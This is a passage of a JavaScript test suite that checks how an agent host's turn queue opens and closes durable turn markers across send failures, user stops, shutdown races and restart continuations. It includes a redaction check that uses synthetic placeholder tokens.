    assert.equal(task.state.markerWritten, 1);
    assert.equal(h.maker.sessions.get(id).sent.length, failure.sent);
    assert.equal(isMarkerOpen(await task.marker()), true, 'kept for the restart to decide');
    assert.equal(await task.restartContinuations(), 1);
  });
}

test('an undispatched marker whose end write fails is closed when the Host shuts down, without closing the next turn', async t => {
  for (const nextTurn of [false, true]) {
    const id = `undispatched-end-retry-${nextTurn}`;
    let failEnd = true;
    const task = await undispatchedMarkerTask(id, { markEnded: async (sessionId, at, _admission, assertUndispatched) => {
      if (failEnd) { failEnd = false; throw new Error('disk full'); }
      return markSessionTurnEndedDurable(sessionId, at, assertUndispatched);
    } });
    let failUser = true;
    const h = createHarness({ ...task.deps, persistMessage: async (sessionId, input) => {
      if (input.role === 'user' && failUser) throw new Error('disk full');
      h.persisted.push({ sessionId, ...input });
    } });
    await h.queue.enqueue(id, { clientId: 'a', text: 'first' });
    await waitFor(() => h.queue.projection(id).error === 'disk full');
    await settle();
    assert.equal(failEnd, false, 'the end write was attempted and failed');
    assert.equal(isMarkerOpen(await task.marker()), true, 'still open after the failed end write');
    if (nextTurn) {
      failUser = false;
      await h.queue.enqueue(id, { clientId: 'b', text: 'second' });
      await waitFor(() => h.maker.sessions.get(id)?.sent.length === 1);
      const running = await task.marker();
      assert.equal(isMarkerOpen(running), true, 'the next turn is open');
      await settle();
      assert.equal(isMarkerOpen(await task.marker()), true, 'and stays open while it runs');
      h.maker.sessions.get(id).emit({ type: 'done', data: {} });
      await settle();
      assert.equal((await task.marker()).activeTurnStartedAt, running.activeTurnStartedAt);
    }
    await h.queue.dispose();
    assert.equal(isMarkerOpen(await task.marker()), false, `nextTurn=${nextTurn} ${JSON.stringify(await task.marker())}`);
    assert.equal(await task.restartContinuations(), 0);
  }
});

function createRealMarkerMaker(t, { send, abort } = {}) {
  const handles = [];
  const agent = {
    capabilities: Object.fromEntries(['switchModel', 'effort', 'setPermissionModeMidSession', 'rewind', 'memory']
      .map(key => [key, { supported: false, reason: 'not-implemented' }]).concat([['permissionModes', []]])),
    startSession: async opts => {
      const queue = [];
      let wake = null;
      const closed = Promise.withResolvers();
      const push = event => { queue.push(event); wake?.(); wake = null; };
      const handle = {
        id: `native-marker-${handles.length}`, agentKind: 'claude-code', model: opts.model, closed: false,
        sent: [],
        send: async (msg, sendOpts) => {
          if (send) return send(handle, msg, sendOpts);
          handle.sent.push(msg);
        },
        steer: async () => {},
        abort: async (...args) => { if (abort) return abort(handle, ...args); },
        close: async () => { handle.closed = true; closed.resolve(); wake?.(); },
        emit: event => push({ source: 'claude-code', ...event }),
        events: async function* () {
          while (!handle.closed) {
            if (queue.length > 0) { yield queue.shift(); continue; }
            await Promise.race([new Promise(resolve => { wake = resolve; }), closed.promise]);
          }
          while (queue.length > 0) yield queue.shift();
        },
        getUsageSnapshot: () => undefined,
        setInteractionResolver: () => {},
      };
      handles.push(handle);
      return handle;
    },
    dispose: async () => {},
  };
  const rows = new Map();
  const storage = {
    create: async meta => { const row = { ...meta, createdAt: Date.now(), updatedAt: Date.now() }; rows.set(row.id, row); return row; },
    get: async id => rows.get(id) ?? null,
    list: async () => [...rows.values()],
    update: async (id, patch) => { const next = { ...rows.get(id), ...patch, updatedAt: Date.now() }; rows.set(id, next); return next; },
    compareAndClearSdkSessionId: async () => false,
    delete: async id => { rows.delete(id); },
  };
  const silent = { trace() {}, debug() {}, info() {}, warn() {}, error() {}, fatal() {}, child() { return silent; } };
  const maker = new Maker({ agents: { 'claude-code': agent }, storage, logger: silent });
  t.after(() => maker.shutdown());
  return { maker, handles };
}

test('real send transaction: a throw in onModelDispatched after assertBeforeVendorDispatch closes the marker and lets retry send once', async t => {
  const id = 'real-tx-on-model-dispatched';
  const task = await undispatchedMarkerTask(id);
  const { maker, handles } = createRealMarkerMaker(t);
  let failAttribution = true;
  const h = createHarness({ ...task.deps, getMaker: () => maker, onModelGroupDispatched: () => {
    if (failAttribution) throw new Error('model attribution failed before vendor send');
  } });
  t.after(() => h.queue.dispose());
  await h.queue.enqueue(id, { clientId: 'a', text: 'first' });
  await waitFor(() => h.queue.projection(id).error === 'model attribution failed before vendor send');
  assert.equal(task.state.markerWritten, 1);
  assert.equal(handles[0]?.sent.length ?? 0, 0, 'handle.send was never entered');
  assert.equal(isMarkerOpen(await task.marker()), false, JSON.stringify(await task.marker()));
  assert.equal(await task.restartContinuations(), 0);
  failAttribution = false;
  await h.queue.closeRuntime(id);
  await h.queue.retryLastError(id);
  await waitFor(() => handles.at(-1)?.sent.length === 1);
  assert.equal(isMarkerOpen(await task.marker()), true);
  handles.at(-1).emit({ type: 'done', data: { status: 'completed' } });
  await waitFor(() => !h.queue.isTurnRunning(id));
  await settle();
  assert.equal(handles.reduce((sum, handle) => sum + handle.sent.length, 0), 1);
  assert.equal(isMarkerOpen(await task.marker()), false);
  assert.equal(await task.restartContinuations(), 0);
});

test('real send transaction: a turnLifecycleObserver veto before provider dispatch closes the marker', async t => {
  const id = 'real-tx-observer-veto';
  const task = await undispatchedMarkerTask(id);
  const { maker, handles } = createRealMarkerMaker(t);
  const create = maker.createSession.bind(maker);
  maker.createSession = async (...args) => {
    const session = await create(...args);
    session.setTurnLifecycleObserver({
      beforeProviderStart() {},
      onDispatching() { throw new Error('observer veto before handle.send'); },
      onUndispatched() {},
      onTerminal() {},
    });
    return session;
  };
  const h = createHarness({ ...task.deps, getMaker: () => maker });
  t.after(() => h.queue.dispose());
  await h.queue.enqueue(id, { clientId: 'a', text: 'first' });
  await waitFor(() => h.queue.projection(id).error === 'observer veto before handle.send');
  assert.equal(task.state.markerWritten, 1);
  assert.equal(handles[0]?.sent.length ?? 0, 0);
  assert.equal(isMarkerOpen(await task.marker()), false, JSON.stringify(await task.marker()));
  assert.equal(await task.restartContinuations(), 0);
});

test('real send transaction: TurnPermissionPolicyUnsupportedError from handle.send closes the marker', async t => {
  const id = 'real-tx-policy-unsupported';
  const task = await undispatchedMarkerTask(id);
  const { maker, handles } = createRealMarkerMaker(t, {
    send: async () => { throw new TurnPermissionPolicyUnsupportedError('claude-code', 'auto'); },
  });
  const h = createHarness({ ...task.deps, getMaker: () => maker });
  t.after(() => h.queue.dispose());
  await h.queue.enqueue(id, { clientId: 'a', text: 'first' });
  await waitFor(() => Boolean(h.queue.projection(id).error));
  assert.equal(task.state.markerWritten, 1);
  assert.equal(handles[0]?.sent.length ?? 0, 0);
  assert.equal(isMarkerOpen(await task.marker()), false, JSON.stringify(await task.marker()));
  assert.equal(await task.restartContinuations(), 0);
});

test('real send transaction: unknown handle.send failure and post-delivery failure keep the marker open', async t => {
  for (const kind of ['unknown', 'unconfirmed', 'post-delivery']) {
    const id = `real-tx-${kind}`;
    const task = await undispatchedMarkerTask(id);
    const { maker, handles } = createRealMarkerMaker(t, {
      send: async (handle, msg) => {
        if (kind === 'unknown') throw new Error('transport broke after provider handoff');
        if (kind === 'unconfirmed') throw new TurnDispatchUnconfirmedError('provider ack timed out');
        handle.sent.push(msg);
      },
    });
    const h = createHarness({
      ...task.deps,
      getMaker: () => maker,
      ...(kind === 'post-delivery' ? { pendingHandoff: {
        peek: async () => 'handoff note',
        consume: () => { throw new Error('post-delivery consume failed'); },
        sealClearBoundary() {},
      } } : {}),
    });
    t.after(() => h.queue.dispose());
    await h.queue.enqueue(id, { clientId: 'a', text: 'first' });
    await waitFor(() => Boolean(h.queue.projection(id).error));
    assert.equal(task.state.markerWritten, 1);
    assert.equal(handles[0]?.sent.length ?? 0, kind === 'post-delivery' ? 1 : 0);
    assert.equal(isMarkerOpen(await task.marker()), true, `kind=${kind} ${JSON.stringify(await task.marker())}`);
    assert.equal(await task.restartContinuations(), 1, `kind=${kind}`);
  }
});

test('real send transaction: interrupted-turn resume failing in onModelDispatched stays resumable once, and stop before dispatch closes it', async t => {
  const id = 'real-tx-interrupted-and-stop';
  const task = await undispatchedMarkerTask(id, { previousStart: Date.now() - 60_000 });
  const { maker, handles } = createRealMarkerMaker(t);
  let failAttribution = true;
  const h = createHarness({ ...task.deps, getMaker: () => maker, onModelGroupDispatched: () => {
    if (failAttribution) throw new Error('model attribution failed on resume');
  } });
  t.after(() => h.queue.dispose());
  await h.queue.enqueue(id, { clientId: 'continue', text: 'continue' });
  await waitFor(() => h.queue.projection(id).error === 'model attribution failed on resume');
  assert.equal(handles[0]?.sent.length ?? 0, 0);
  assert.equal(isMarkerOpen(await task.marker()), true, 'keeps original interrupted turn');
  assert.equal(await task.restartContinuations(), 1);
  failAttribution = false;
  await h.queue.closeRuntime(id);
  await h.queue.retryLastError(id);
  await waitFor(() => handles.at(-1)?.sent.length === 1);
  handles.at(-1).emit({ type: 'done', data: { status: 'completed' } });
  await waitFor(() => !h.queue.isTurnRunning(id));
  await settle();
  assert.equal(handles.reduce((sum, handle) => sum + handle.sent.length, 0), 1);
  assert.equal(isMarkerOpen(await task.marker()), false);
  assert.equal(await task.restartContinuations(), 0);

  for (const resumed of [false, true]) {
    const stopId = `real-tx-stop-${resumed}`;
    const stopTask = await undispatchedMarkerTask(stopId, { previousStart: resumed ? Date.now() - 60_000 : null });
    const abortGate = Promise.withResolvers();
    let stopping = null;
    let onModelDispatchedThrows = 0;
    const stopMaker = createRealMarkerMaker(t, { abort: () => abortGate.promise });
    const stopH = createHarness({
      ...stopTask.deps,
      getMaker: () => stopMaker.maker,
      onModelGroupDispatched: () => {
        onModelDispatchedThrows += 1;
        stopping = stopH.queue.stop(stopId);
        throw new Error('model attribution failed during stop race');
      },
    });
    t.after(() => stopH.queue.dispose());
    await stopH.queue.enqueue(stopId, { clientId: 's', text: 'stop me' });
    await waitFor(() => onModelDispatchedThrows === 1);
    await settle();
    abortGate.resolve();
    await stopping;
    await settle();
    assert.equal(onModelDispatchedThrows, 1, 'stop raced with onModelDispatched throw');
    assert.equal(stopMaker.handles[0]?.sent.length ?? 0, 0);
    assert.ok(stopH.events.some(e => e.type === 'input_receipt' && e.sessionId === stopId && e.status === 'interrupted'));
    assert.equal(isMarkerOpen(await stopTask.marker()), false, `resumed=${resumed} ${JSON.stringify(await stopTask.marker())}`);
    assert.equal(await stopTask.restartContinuations(), 0, `resumed=${resumed}`);
  }
});

test('real send transaction: TurnDispatchRejectedError closes an ordinary marker and preserves an interrupted turn', async t => {
  for (const resumed of [false, true]) {
    const id = `real-tx-rejected-${resumed}`;
    const task = await undispatchedMarkerTask(id, { previousStart: resumed ? Date.now() - 60_000 : null });
    const { maker, handles } = createRealMarkerMaker(t, {
      send: async () => { throw new TurnDispatchRejectedError('provider rejected before dispatch'); },
    });
    const h = createHarness({ ...task.deps, getMaker: () => maker });
    t.after(() => h.queue.dispose());
    await h.queue.enqueue(id, { clientId: 'a', text: 'first' });
    await waitFor(() => Boolean(h.queue.projection(id).error));
    await settle();
    assert.equal(handles[0]?.sent.length ?? 0, 0);
    assert.equal(isMarkerOpen(await task.marker()), resumed, `resumed=${resumed} ${JSON.stringify(await task.marker())}`);
    assert.equal(await task.restartContinuations(), resumed ? 1 : 0, `resumed=${resumed}`);
  }
});

test('real send transaction: a remote send the transaction knows was never written closes an ordinary marker and preserves an interrupted turn', async t => {
  for (const resumed of [false, true]) {
    const id = `real-tx-remote-unwritten-${resumed}`;
    const task = await undispatchedMarkerTask(id, { previousStart: resumed ? Date.now() - 60_000 : null });
    const { maker, handles } = createRealMarkerMaker(t, {
      send: async () => { throw new RemoteAgentRemoteError({ code: 'TURN_DISPATCH_REJECTED', message: 'peer refused' }); },
    });
    const h = createHarness({ ...task.deps, getMaker: () => maker });
    t.after(() => h.queue.dispose());
    await h.queue.enqueue(id, { clientId: 'a', text: 'first' });
    await waitFor(() => Boolean(h.queue.projection(id).error));
    assert.equal(task.state.markerWritten, 1);
    assert.equal(handles[0]?.sent.length ?? 0, 0);
    assert.equal(isMarkerOpen(await task.marker()), resumed, `resumed=${resumed} ${JSON.stringify(await task.marker())}`);
    assert.equal(await task.restartContinuations(), resumed ? 1 : 0, `resumed=${resumed}`);
  }
});

test('real send transaction: cancelled TurnDispatchRejectedError closes an ordinary marker and preserves an interrupted turn', async t => {
  for (const resumed of [false, true]) {
    const id = `real-tx-shutdown-rejected-${resumed}`;
    const task = await undispatchedMarkerTask(id, { previousStart: resumed ? Date.now() - 60_000 : null });
    const entered = Promise.withResolvers();
    const { maker, handles } = createRealMarkerMaker(t, {
      send: async (_handle, _msg, sendOpts) => {
        entered.resolve();
        await new Promise((_resolve, reject) => {
          sendOpts.signal.addEventListener('abort', () => reject(new TurnDispatchRejectedError('pi send cancelled before acceptance')), { once: true });
        });
      },
    });
    const h = createHarness({ ...task.deps, getMaker: () => maker });
    await h.queue.enqueue(id, { clientId: 'a', text: 'first' });
    await entered.promise;
    await h.queue.dispose();
    assert.equal(handles[0]?.sent.length ?? 0, 0);
    assert.equal(isMarkerOpen(await task.marker()), resumed, `resumed=${resumed} ${JSON.stringify(await task.marker())}`);
    assert.equal(await task.restartContinuations(), resumed ? 1 : 0, `resumed=${resumed}`);
  }
});

test('real send transaction: active user stop after onProviderDispatch with an unknown error still closes the marker', async t => {
  for (const timing of ['sync-abort', 'async-after-abort', 'stop-then-shutdown']) {
    for (const resumed of [false, true]) {
      const id = `real-tx-user-stop-mid-send-${timing}-${resumed}`;
      const task = await undispatchedMarkerTask(id, { previousStart: resumed ? Date.now() - 60_000 : null });
      const entered = Promise.withResolvers();
      const releaseSend = Promise.withResolvers();
      const sendSettled = Promise.withResolvers();
      const { maker, handles } = createRealMarkerMaker(t, {
        send: async (_handle, _msg, sendOpts) => {
          entered.resolve();
          try {
            if (timing === 'sync-abort') {
              await new Promise((_resolve, reject) => {
                sendOpts.signal.addEventListener('abort', () => reject(new Error('transport interrupted after user stop')), { once: true });
              });
            } else {
              await releaseSend.promise;
              throw new Error('transport interrupted after user stop');
            }
          } finally {
            sendSettled.resolve();
          }
        },
      });
      const h = createHarness({ ...task.deps, getMaker: () => maker });
      t.after(() => h.queue.dispose());
      await h.queue.enqueue(id, { clientId: 'a', text: 'first' });
      await entered.promise;
      await h.queue.stop(id);
      if (timing === 'async-after-abort') {
        releaseSend.resolve();
        await sendSettled.promise;
      }
      if (timing === 'stop-then-shutdown') {
        const quitting = beginSessionTurnEndedSuppression();
        try {
          const disposed = h.queue.dispose();
          releaseSend.resolve();
          await sendSettled.promise;
          await disposed;
        } finally {
          quitting();
        }
      }
      await settle();
      assert.equal(handles[0]?.sent.length ?? 0, 0);
      assert.equal(isMarkerOpen(await task.marker()), false, `timing=${timing} resumed=${resumed} ${JSON.stringify(await task.marker())}`);
      assert.equal(await task.restartContinuations(), 0, `timing=${timing} resumed=${resumed}`);
    }
  }
});

test('a user stop still closes the marker when the Host starts quitting before the engine reports the end', async t => {
  for (const doneArrives of [false, true]) {
    for (const resumed of [false, true]) {
      const id = `user-stop-then-quit-${doneArrives}-${resumed}`;
      const task = await undispatchedMarkerTask(id, { previousStart: resumed ? Date.now() - 60_000 : null });
      const { maker, handles } = createRealMarkerMaker(t);
      const h = createHarness({ ...task.deps, getMaker: () => maker, groupCardsActive: () => true });
      t.after(() => h.queue.dispose());
      await h.queue.enqueue(id, { clientId: 'a', text: 'first' });
      await waitFor(() => handles[0]?.sent.length === 1);
      assert.equal(isMarkerOpen(await task.marker()), true);
      let quitting;
      const offHubEvent = h.onHubEvent(event => {
        if (event.type !== 'turn_stopped') return;
        offHubEvent();
        queueMicrotask(() => {
          quitting = beginSessionTurnEndedSuppression();
          h.queue.beginStop();
          if (doneArrives) handles[0].emit({ type: 'done', data: {} });
        });
      });
      try {
        await h.queue.stop(id);
        assert.ok(quitting, 'quitting starts while the stop is still settling');
        await h.queue.dispose();
      } finally {
        quitting?.();
      }
      const label = `doneArrives=${doneArrives} resumed=${resumed}`;
      assert.equal(isMarkerOpen(await task.marker()), false, `${label} ${JSON.stringify(await task.marker())}`);
      assert.equal(await task.restartContinuations(), 0, label);
    }
  }
});

for (const { engine, pending } of [
  { engine: 'busy', pending: 'reply' },
  { engine: 'idle', pending: 'reply' },
  { engine: 'idle', pending: 'completion' },
]) {
  test(`a user stop with the engine ${engine} closes the marker when quitting overtakes the last ${pending} write`, async t => {
    for (const resumed of [false, true]) {
      const id = `user-stop-end-then-quit-${engine}-${pending}-${resumed}`;
      const task = await undispatchedMarkerTask(id, { previousStart: resumed ? Date.now() - 60_000 : null });
      let running = true;
      const { maker, handles } = createRealMarkerMaker(t, { abort: async () => { if (engine === 'idle') running = false; } });
      const writing = Promise.withResolvers();
      const release = Promise.withResolvers();
      const hold = async () => { writing.resolve(); await release.promise; };
      const ended = [];
      const h = createHarness({ ...task.deps, getMaker: () => maker, groupCardsActive: () => true,
        markEnded: async (...args) => {
          const written = await task.deps.markEnded(...args);
          ended.push(written);
          return written;
        },
        persistMessage: async (_sessionId, input) => { if (pending === 'reply' && input.role === 'assistant') await hold(); } });
      t.after(() => h.queue.dispose());
      await h.queue.enqueue(id, { clientId: 'a', text: 'first' });
      await waitFor(() => handles[0]?.sent.length === 1);
      handles[0].isTurnRunning = () => running;
      handles[0].emit({ type: 'text', data: { text: 'partial reply' } });
      await settle();
      if (pending === 'completion') {
        const { drizzle } = unitDatabase;
        const select = drizzle.select;
        const restore = () => { drizzle.select = select; };
        t.after(restore);
        drizzle.select = function (fields, ...rest) {
          if (!fields?.agentMeta) return select.call(this, fields, ...rest);
          restore();
          return { from: () => ({ where: () => ({ limit: async () => { await hold(); return []; } }) }) };
        };
      }
      const offHubEvent = h.onHubEvent(event => {
        if (event.type !== 'turn_stopped') return;
        offHubEvent();
        queueMicrotask(() => {
          running = false;
          handles[0].emit({ type: 'done', data: {} });
        });
      });
      const stopped = h.queue.stop(id);
      await writing.promise;
      await settle();
      const quitting = beginSessionTurnEndedSuppression();
      try {
        const disposed = h.queue.dispose();
        release.resolve();
        await stopped;
        await disposed;
      } finally {
        quitting();
      }
      const label = `resumed=${resumed} ${JSON.stringify(ended)}`;
      assert.equal(ended.filter(written => written !== false).length, 1, label);
      assert.equal(isMarkerOpen(await task.marker()), false, label);
      assert.equal(await task.restartContinuations(), 0, label);
    }
  });
}

test('stopping a resumed turn before its Session exists closes the earlier marker before a quit', async t => {
  const id = 'resume-stop-before-session';
  const task = await undispatchedMarkerTask(id, { previousStart: Date.now() - 60_000 });
  const { maker, handles } = createRealMarkerMaker(t);
  const checking = Promise.withResolvers();
  const release = Promise.withResolvers();
  const h = createHarness({ ...task.deps, getMaker: () => maker, groupCardsActive: () => true,
    statDirectory: async () => { checking.resolve(); await release.promise; return { isDirectory: () => true }; } });
  t.after(() => h.queue.dispose());
  t.after(() => release.resolve());
  const sending = h.queue.enqueue(id, { clientId: 'a', text: 'continue' });
  await checking.promise;
  assert.equal(h.queue.isTurnRunning(id), true);
  assert.equal(maker.getSession(id), undefined);
  const quit = Promise.withResolvers();
  const offHubEvent = h.onHubEvent(event => {
    if (event.type !== 'turn_stopped') return;
    offHubEvent();
    setImmediate(() => {
      const quitting = beginSessionTurnEndedSuppression();
      quit.resolve(h.queue.dispose().finally(quitting));
      release.resolve();
    });
  });
  await h.queue.abortSession(id);
  await quit.promise;
  await sending;
  assert.equal(task.state.markerWritten, 0);
  assert.equal(handles.length, 0);
  assert.equal(isMarkerOpen(await task.marker()), false, JSON.stringify(await task.marker()));
});

test('stopping a direct Host turn closes its marker before a quit that starts right after the stop', async t => {
  const id = 'direct-stop-then-quit';
  const task = await undispatchedMarkerTask(id);
  const maker = createFakeMaker();
  const session = await maker.createSession({ id, agentKind: 'claude-code' });
  const h = createHarness({ ...task.deps, getMaker: () => maker, groupCardsActive: () => true });
  t.after(() => h.queue.dispose());
  await h.queue.beginHostTurn(id);
  assert.equal(isMarkerOpen(await task.marker()), true);
  session.isTurnRunning = () => false;
  const quit = Promise.withResolvers();
  const offHubEvent = h.onHubEvent(event => {
    if (event.type !== 'turn_stopped') return;
    offHubEvent();
    setImmediate(() => {
      const quitting = beginSessionTurnEndedSuppression();
      quit.resolve(h.queue.dispose().finally(quitting));
    });
  });
  await h.queue.stop(id);
  await quit.promise;
  assert.equal(isMarkerOpen(await task.marker()), false, JSON.stringify(await task.marker()));
  assert.equal(await task.restartContinuations(), 0);
});

for (const reply of [true, false]) {
  test(`a group turn whose stop was rejected ${reply ? 'still completes' : 'is cancelled only once its real Session is closed'}`, async t => {
    const id = `rejected-stop-real-session-${reply}`;
    const task = await undispatchedMarkerTask(id);
    let running = true;
    const { maker, handles } = createRealMarkerMaker(t, { abort: async () => { running = false; } });
    const terminals = [];
    const h = createHarness({ ...task.deps, getMaker: () => maker, groupCardsActive: () => true,
      onGroupTerminal: terminal => { terminals.push({ ...terminal, closed: handles[0].closed }); } });
    t.after(() => h.queue.dispose());
    await h.queue.enqueue(id, { clientId: 'a', text: 'first' });
    await waitFor(() => handles[0]?.sent.length === 1);
    handles[0].isTurnRunning = () => running;
    handles[0].wasStopRejected = () => !running;
    handles[0].emit({ type: 'text', data: { text: 'Last message' } });
    await settle();
    t.mock.timers.enable({ apis: ['setTimeout', 'Date'], now: Date.now() });
    t.after(() => t.mock.timers.reset());
    const elapse = async seconds => { for (let i = 0; i < seconds; i += 1) { t.mock.timers.tick(1_000); await settle(); } };
    await assert.rejects(h.queue.abortSession(id), /Stop request was rejected/);
    await elapse(14);
    assert.deepEqual(terminals, []);
    if (reply) handles[0].emit({ type: 'done', data: { result: 'Finished reply' } });
    await settle();
    await elapse(20);
    assert.equal(terminals.length, 1, JSON.stringify(terminals));
    assert.equal(terminals[0].outcome, 'done');
    assert.equal(terminals[0].interrupted === true, !reply);
    assert.equal(terminals[0].resultText, reply ? 'Finished reply' : '');
    if (!reply) assert.equal(maker.getSession(id), undefined);
  });
}

test('real send transaction: unknown handle.send failure cancelled by shutdown keeps the marker open', async t => {
  const id = 'real-tx-shutdown-mid-send';
  const task = await undispatchedMarkerTask(id);
  const entered = Promise.withResolvers();
  const { maker, handles } = createRealMarkerMaker(t, {
    send: async (_handle, _msg, sendOpts) => {
      entered.resolve();
      await new Promise((_resolve, reject) => {
        sendOpts.signal.addEventListener('abort', () => reject(new Error('transport interrupted mid-send')), { once: true });
      });
    },
  });
  const h = createHarness({ ...task.deps, getMaker: () => maker });
  await h.queue.enqueue(id, { clientId: 'a', text: 'first' });
  await entered.promise;
  await h.queue.dispose();
  assert.equal(handles[0]?.sent.length ?? 0, 0);
  assert.equal(isMarkerOpen(await task.marker()), true, JSON.stringify(await task.marker()));
  assert.equal(await task.restartContinuations(), 1);
});

test('real send transaction: stop-time marker end write failure retries cleanly during quit suppression', async t => {
  const id = 'real-tx-stop-end-fail-then-quit';
  let markEndedCalls = 0;
  const task = await undispatchedMarkerTask(id, {
    markEnded: async (sessionId, at, _admission, assertUndispatched) => {
      markEndedCalls += 1;
      if (markEndedCalls === 1) throw new Error('SQLITE_FULL: transient stop-time end write failure');
      return markSessionTurnEndedDurable(sessionId, at, assertUndispatched);
    },
  });
  const entered = Promise.withResolvers();
  const releaseSend = Promise.withResolvers();
  const sendSettled = Promise.withResolvers();
  const { maker } = createRealMarkerMaker(t, {
    send: async () => {
      entered.resolve();
      try {
        await releaseSend.promise;
        throw new Error('transport interrupted after user stop');
      } finally {
        sendSettled.resolve();
      }
    },
  });
  const h = createHarness({ ...task.deps, getMaker: () => maker });
  await h.queue.enqueue(id, { clientId: 'a', text: 'first' });
  await entered.promise;
  await h.queue.stop(id);
  const quitting = beginSessionTurnEndedSuppression();
  try {
    const disposed = h.queue.dispose();
    releaseSend.resolve();
    await sendSettled.promise;
    await disposed;
  } finally {
    quitting();
  }
  await settle();
  assert.ok(markEndedCalls >= 2, `expected close() retry after initial write failure, got markEndedCalls=${markEndedCalls}`);
  assert.equal(isMarkerOpen(await task.marker()), false, JSON.stringify(await task.marker()));
  assert.equal(await task.restartContinuations(), 0);
  assert.equal(h.persisted.filter(row => row.role === 'error').length, 0, 'explicit user stop must not write a shutdown failure row');
});

const syntheticRedactionToken = suffix => `${'sk'}-${suffix}`;
const syntheticShutdownBearerToken = syntheticRedactionToken('secret-token-1234567890');
const syntheticShutdownAnthropicToken = syntheticRedactionToken('ant-api03-secretvalue1234567890');

test('real send transaction: shutdown undispatched rejection writes visible error row before closing marker, and keeps marker open if error write fails or profile is held', async t => {
  for (const mode of ['persisted', 'error-write-fails', 'interrupted-turn', 'desktop-hold']) {
    const id = `real-tx-shutdown-error-row-${mode}`;
    const order = [];
    let markEndedCalls = 0;
    const task = await undispatchedMarkerTask(id, {
      previousStart: mode === 'interrupted-turn' ? Date.now() - 60_000 : null,
      markEnded: async (sessionId, at, _admission, assertUndispatched) => {
        markEndedCalls += 1;
        order.push('markEnded');
        return markSessionTurnEndedDurable(sessionId, at, assertUndispatched);
      },
    });
    const entered = Promise.withResolvers();
    const { maker, handles } = createRealMarkerMaker(t, {
      abort: async () => {
        await settle(5);
      },
      send: async (_handle, _msg, sendOpts) => {
        entered.resolve();
        await new Promise((_resolve, reject) => {
          sendOpts.signal.addEventListener('abort', () => {
            if (mode === 'desktop-hold') h.queue.holdForDesktop('Desktop is using the profile');
            reject(new TurnDispatchRejectedError(`pi send cancelled before acceptance (Authorization: Bearer ${syntheticShutdownBearerToken})`));
          }, { once: true });
        });
      },
    });
    const h = createHarness({
      ...task.deps,
      getMaker: () => maker,
      persistMessage: async (sessionId, input, options) => {
        if (input.role === 'error') {
          options?.assertCommit?.();
          if (mode === 'error-write-fails') throw new Error('SQLITE_FULL: error row failed');
          order.push('error-row');
        }
        h.persisted.push({ sessionId, ...input });
        return { id: `msg-${h.persisted.length}`, sessionId, ...input };
      },
    });
    await h.queue.enqueue(id, { clientId: 'a', text: 'important message' });
    await entered.promise;
    const quitting = beginSessionTurnEndedSuppression();
    try {
      await h.queue.dispose();
    } finally {
      quitting();
    }
    await settle();
    assert.equal(handles[0]?.sent.length ?? 0, 0);
    const userRows = h.persisted.filter(row => row.role === 'user');
    const errorRows = h.persisted.filter(row => row.role === 'error');
    assert.equal(userRows.length, 1, `mode=${mode}`);
    if (mode === 'persisted') {
      assert.equal(errorRows.length, 1, `mode=${mode}`);
      const persistedMessage = errorRows[0].content?.message ?? '';
      assert.match(persistedMessage, /pi send cancelled before acceptance/);
      assert.equal(persistedMessage.includes(syntheticShutdownBearerToken), false, 'shutdown error row must redact sensitive tokens');
      assert.equal(typeof errorRows[0].content?.occurredAtMs, 'number');
      assert.deepEqual(order, ['error-row', 'markEnded'], 'failure row must be persisted before closing the marker');
      assert.equal(isMarkerOpen(await task.marker()), false, JSON.stringify(await task.marker()));
      assert.equal(await task.restartContinuations(), 0);
    } else {
      assert.equal(errorRows.length, 0, `mode=${mode} errorRows=${JSON.stringify(errorRows)}`);
      assert.equal(markEndedCalls, 0, `mode=${mode} must not close marker`);
      assert.equal(isMarkerOpen(await task.marker()), true, `mode=${mode} ${JSON.stringify(await task.marker())}`);
      assert.equal(await task.restartContinuations(), 1, `mode=${mode}`);
    }
  }
});

test('real send transaction: settleUndispatchedMarker still closes marker when prior finish settlement rejected', async t => {
  const id = 'real-tx-settlement-chain-rejected';
  const task = await undispatchedMarkerTask(id);
  let markEndedCalls = 0;
  let stopping = false;
  const entered = Promise.withResolvers();
  const abortFinished = Promise.withResolvers();
  const { maker } = createRealMarkerMaker(t, {
    abort: async () => {
      await Promise.resolve();
      await Promise.resolve();
    },
    send: async (_handle, _msg, sendOpts) => {
      entered.resolve();
      await new Promise((_resolve, reject) => {
        sendOpts.signal.addEventListener('abort', () => {
          reject(new TurnDispatchRejectedError('rejected during shutdown after finish rejected'));
        }, { once: true });
      });
    },
  });
  const origCreate = maker.createSession.bind(maker);
  maker.createSession = async opts => {
    const session = await origCreate(opts);
    const origSend = session.send.bind(session);
    session.send = async (...args) => {
      const res = await origSend(...args);
      await abortFinished.promise;
      return res;
    };
    return session;
  };
  const executor = createTurnExecutor({
    ...task.deps,
    markEnded: async (sessionId, at, admission, assertUndispatched) => {
      markEndedCalls += 1;
      return task.deps.markEnded(sessionId, at, admission, assertUndispatched);
    },
    getMaker: () => maker,
    hub: createEventHub(),
    isCurrent: () => true,
    assertCurrent() {},
    isStoppingRuntime: () => stopping,
    isCoordinatorErrorCurrent: () => true,
    publishCoordinatorProjection() {},
    statDirectory: async () => ({ isDirectory: () => true }),
    admitLocalRoute: async () => {},
    persistMessage: async () => {},
    onPersistenceError() {},
    onTurnDone() {},
    onTerminal: () => {
      throw new Error('simulated onTerminal failure inside finish settlement');
    },
  });
  let sendEarlyError = null;
  const sendPromise = executor.send(id, 'hello', { agentKind: 'claude-code', model: 'stored-model', workingDir: '/tmp', providerId: 'xd', permissionMode: 'ask', planMode: false }, {}).catch(err => {
    sendEarlyError = err;
    entered.resolve();
  });
  await entered.promise;
  assert.equal(sendEarlyError, null, `send failed before handle.send: ${sendEarlyError?.stack ?? sendEarlyError}`);
  stopping = true;
  await executor.abort(id).catch(() => {});
  abortFinished.resolve();
  await sendPromise;
  await settle();
  assert.ok(markEndedCalls > 0, 'settleUndispatchedMarker must run markOrdinaryTurnEnded before close()');
  assert.equal(isMarkerOpen(await task.marker()), false, JSON.stringify(await task.marker()));
  await assert.rejects(executor.close(id, () => true), /simulated onTerminal failure inside finish settlement/);
  assert.equal(await task.restartContinuations(), 0);
});

test('real send transaction: stop-time marker pre-close waits through Desktop hold and closes after release', async t => {
  const id = 'real-tx-stop-preclose-desktop-hold';
  let markEndedCalls = 0;
  const task = await undispatchedMarkerTask(id, {
    markEnded: async (sessionId, at, _admission, assertUndispatched) => {
      markEndedCalls += 1;
      return markSessionTurnEndedDurable(sessionId, at, assertUndispatched);
    },
  });
  const entered = Promise.withResolvers();
  const releaseSend = Promise.withResolvers();
  const sendSettled = Promise.withResolvers();
  let holdOnAbort = null;
